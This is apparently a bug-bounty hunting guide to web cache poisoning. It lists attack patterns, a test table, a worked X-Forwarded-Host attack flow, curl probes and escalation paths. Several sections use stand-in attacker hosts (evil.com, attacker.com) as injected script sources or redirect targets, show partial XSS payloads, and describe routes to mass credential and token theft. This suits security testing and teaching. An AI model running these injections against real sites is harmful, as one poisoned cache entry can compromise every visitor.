# 💾 Cache Poisoning — Weaponizing CDN Behavior

Web cache poisoning exploits the gap between what the cache considers the "key" (URL, Host) and what the backend actually processes (headers, cookies, query params). Inject malicious content via unkeyed inputs → cache stores the poisoned response → every subsequent visitor gets your payload. One request poisons thousands of users.

## Triggers — What to Look For

- **CDN/reverse proxy in front of the app** — Cloudflare, CloudFront, Fastly, Varnish, Akamai
- **Response varies based on headers not in cache key** — `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`
- **`Vary` header missing or incomplete** — backend uses a header but cache doesn't key on it
- **Static assets served through the same cache** — JS/CSS files are prime poisoning targets
- **Fat GET requests accepted** — request body on GET treated as input but not keyed
- **Query parameter normalization differences** — cache and backend parse `?a=1&a=2` differently

## Mind Training — Patterns from Real Bugs

1. **"X-Forwarded-Host header reflected in cached response"** → James Kettle discovered that sending `X-Forwarded-Host: evil.com` caused the backend to generate `<script src="https://evil.com/app.js">` in the response. Cache stored it. Every visitor loaded attacker's JS. ($8,000+ — multiple HackerOne programs; research published at Black Hat USA 2018)

2. **"X-Forwarded-Scheme: http forces redirect through cache"** → Backend sees `X-Forwarded-Scheme: http`, issues 301 redirect to HTTPS version. But the redirect URL uses `X-Forwarded-Host`. Poison with both headers → cached redirect sends all users to attacker domain. (James Kettle — $5,000+ Unity)

3. **"Fat GET: request body on GET parsed by backend, ignored by cache"** → Some frameworks (Ruby on Rails, Django) parse GET request bodies. Cache keys only on URL + headers. Send `GET /search` with body `q=<script>...` → backend processes it, cache stores the XSS response. (James Kettle research — Practical Web Cache Poisoning)

4. **"Cache key normalization: URL-decoded by cache, not by backend"** → Cache normalizes `/path%2f..%2fadmin` to `/path/../admin` → `/admin` (cache hit on `/admin`). Backend doesn't normalize → processes as `/path%2f..%2fadmin` (different page). Poison the `/admin` cache entry with arbitrary content. ($3,000-$7,000 — CDN-specific findings)

5. **"Param miner found unkeyed `utm_content` parameter reflecting in page"** → Marketing parameters like `utm_*` are often stripped from cache keys for analytics efficiency. If `utm_content` value reflects in the page HTML, inject XSS via `?utm_content="><script>...` → cached for all visitors. (Shubham Shah — $6,000 HackerOne program)

6. **"CloudFront treats path parameters differently than origin"** → CloudFront includes path in cache key but ignores semicolons as path parameters. Backend (Spring) treats `;` as path parameter delimiter. `/static/app.js;malicious=payload` → CloudFront caches as `/static/app.js`, backend processes the parameter. (CVE-2020-13579 pattern — multiple apps)

7. **"Multiple Host headers: cache keys on first, backend uses second"** → Send two `Host:` headers. Varnish keys on the first, backend Apache uses the second. Poison response with attacker's Host value while cache thinks it's the legitimate domain. ($4,500 — Cloudflare-fronted applications)

8. **"Cache poisoning via `Accept-Language` without Vary"** → Backend returns localized content based on `Accept-Language` but the cache doesn't include it in the key. Poison the cache with `Accept-Language: xx` → all users see a broken/manipulated page or get redirected to attacker-controlled localization endpoint. ($3,000 — Fastly-cached sites)

9. **"Web cache deception ≠ cache poisoning but same infrastructure"** → Force victim to visit `/account/settings/nonexistent.css` → cache stores their authenticated response as a static file → attacker fetches the cached URL → gets victim's account page with PII/tokens. (Omer Gil — PayPal $3,000+, multiple programs)

10. **"Response header injection → cache poisoned with malicious `Location`"** → If you can inject headers via CRLF in an unkeyed parameter, add `Location: https://evil.com` → cached 301 redirect for all users. (James Kettle — combined with cache poisoning for mass exploitation)


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| CDN in front (Cloudflare, CloudFront, Fastly) | Unkeyed header reflection | Kettle, Black Hat USA 2018 |
| `X-Forwarded-Host` header | Reflected in redirect or script src | Kettle, multiple $8,000+ |
| `X-Forwarded-Scheme: http` header | Cache poisoned redirect to HTTPS | Kettle, Unity $5,000+ |
| Marketing params (utm_*) in URLs | Unkeyed param reflecting in response | Shubham Shah, $6,000 |
| Vary header missing or incomplete | Unkeyed header manipulation | Multiple programs |
| Static JS/CSS files through cache | Prime cache poisoning target | Multiple (2020-2024) |
| `Accept-Language` changing content | Unkeyed localization parameter | Fastly-cached sites |
| GET with request body (fat GET) | Body parsed by backend, not cached | Kettle research |

## Real-World Attack Flow: X-Forwarded-Host Cache Poisoning

```
Step 1: Check if X-Forwarded-Host is reflected
Request:
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com

Response:
200 OK
<script src="https://attacker.com/static/app.js"></script>  <- REFLECTED!

Step 2: Check if the response is cached
Request (from different IP):
GET / HTTP/1.1
Host: target.com

Response:
200 OK
<script src="https://attacker.com/static/app.js"></script>  <- CACHED!

Age: 45  <- Cache HIT from CDN

Step 3: Impact
Every visitor to target.com/ now loads JS from attacker.com
-> Stored XSS at scale without any database write
```

## Detection Pipeline

```bash
# Use Param Miner (Burp extension) to find unkeyed inputs
# Or manually test:

# Test X-Forwarded-Host
curl -s -H "X-Forwarded-Host: testreflected.com" https://target.com | grep -i "testreflected"

# Test X-Forwarded-Scheme
curl -s -H "X-Forwarded-Scheme: http" -H "X-Forwarded-Host: attacker.com" https://target.com

# Test unkeyed query params
curl -s "https://target.com/?utm_test=reflected123" | grep -i "reflected123"

# Test fat GET (body on GET request)
curl -s -X GET -d "reflected=testvalue" https://target.com/search

# Test cache status
curl -sI https://target.com/ | grep -i "x-cache\|cf-cache\|age:"
```

## Validation Checklist

- [ ] **Confirm caching**: Send request twice, check `X-Cache: HIT` or `Age:` header increasing on second request
- [ ] **Identify unkeyed inputs**: Use Param Miner extension to find headers/params processed by backend but not in cache key
- [ ] **Poison and verify**: Send poisoned request, then fetch same URL from different IP/session — confirm poisoned response served
- [ ] **Demonstrate impact**: Show XSS execution, redirect to attacker domain, or sensitive data exposure in cached response
- [ ] **Cache scope**: Determine if poison affects one URL or can be extended to high-traffic pages (homepage, login, JS bundles)

## Escalation Paths

- **Unkeyed header reflection → Stored XSS at scale**: Poison JS bundles or homepage → XSS on every visitor without any stored payload in the database
- **Cache poisoning → Phishing redirect**: Poison login page with redirect → mass credential theft
- **Cache deception → PII/Token theft**: Trick users into caching authenticated responses → steal sessions, API keys, personal data
- **Chained with open redirect**: Poison cache with redirect → chain to OAuth token theft
- **DoS via cache poisoning**: Poison with 400/500 error responses → legitimate content becomes unreachable for TTL duration

## NEXT — Related Classes

- **→ 04-xss.md** — Cache poisoning most commonly delivers stored XSS at scale
- **→ 05-ssrf.md** — X-Forwarded-Host manipulation overlaps with SSRF header injection
- **→ 18-cors.md** — CORS headers in cached responses can be poisoned to enable cross-origin attacks
